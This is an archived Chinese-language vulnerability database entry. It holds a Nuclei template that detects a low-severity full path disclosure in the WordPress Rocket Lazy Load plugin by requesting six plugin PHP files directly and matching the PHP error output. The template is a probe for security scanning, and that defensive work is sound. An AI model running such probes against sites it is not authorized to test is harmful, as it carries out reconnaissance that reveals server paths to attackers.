---
title: 'wordpress-rocket-lazy-load-fpd: WordPress LazyLoad Plugin - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Rocket Lazy Load
published: '2026-02-03'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-rocket-lazy-load-fpd.yaml
biupoc_url: https://poc.biu.life/ti/jI1gRPVra56mcWbxyTPw6dOZYu8DYLxV4RgFsrsuBX0X5-L9B1EHud15MD6z7L8WV3-rECIMbxoEjKEUltxNxR-OpPBYSDHUJyy7xZVp51qpgVc1fCsY7gr3VQhhwKPpWHw
references:
- https://cve.imfht.com/poc_detail/46611d2757eee0adf2c72a07b14a0cc03b9a3b39
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-rocket-lazy-load-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://github.com/projectdiscovery/nuclei-templates
- https://wordpress.org/plugins/rocket-lazy-load/
---

# wordpress-rocket-lazy-load-fpd: WordPress LazyLoad Plugin - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jI1gRPVra56mcWbxyTPw6dOZYu8DYLxV4RgFsrsuBX0X5-L9B1EHud15MD6z7L8WV3-rECIMbxoEjKEUltxNxR-OpPBYSDHUJyy7xZVp51qpgVc1fCsY7gr3VQhhwKPpWHw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Rocket Lazy Load
- **收录日期**：2026-02-03
- **PoC 状态**：Public

## 描述

WordPress Plugin LazyLoad files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wordpress-rocket-lazy-load-fpd

info:
  name: WordPress LazyLoad Plugin - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin LazyLoad files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/rocket-lazy-load/
  metadata:
    verified: true
    max-request: 6
    publicwww-query: "/plugins/rocket-lazy-load"
  tags: wp,wordpress,wp-plugin,fpd,rocket-lazy-load,misconfig,vuln

http:
  - method: GET
    path:

      - "{{BaseURL}}/wp-content/plugins/rocket-lazy-load/src/Subscriber/AdminPageSubscriber.php"
      - "{{BaseURL}}/wp-content/plugins/rocket-lazy-load/src/Subscriber/LazyloadSubscriber.php"
      - "{{BaseURL}}/wp-content/plugins/rocket-lazy-load/src/ServiceProvider/AdminServiceProvider.php"
      - "{{BaseURL}}/wp-content/plugins/rocket-lazy-load/src/ServiceProvider/ImagifyNoticeServiceProvider.php"
      - "{{BaseURL}}/wp-content/plugins/rocket-lazy-load/src/ServiceProvider/LazyloadServiceProvider.php"
      - "{{BaseURL}}/wp-content/plugins/rocket-lazy-load/src/ServiceProvider/SubscribersServiceProvider.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "rocket-lazy-load")'
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 490a004630440220579e7147fcde1b59813c9429a70ef414eaeab6ef825c0eb29edfaa8fc17cca2d02200ad79b90966c07fe2fa40a400deb9f69f0a3178e8b85a23642c58b9a6039efe9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-rocket-lazy-load-fpd-wordpress-lazyload-plugin-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-rocket-lazy-load-fpd-wordpress-lazyload-plugin-full-path-disclosure.yaml)


## 参考链接

- https://cve.imfht.com/poc_detail/46611d2757eee0adf2c72a07b14a0cc03b9a3b39
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-rocket-lazy-load-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://github.com/projectdiscovery/nuclei-templates
- https://wordpress.org/plugins/rocket-lazy-load/
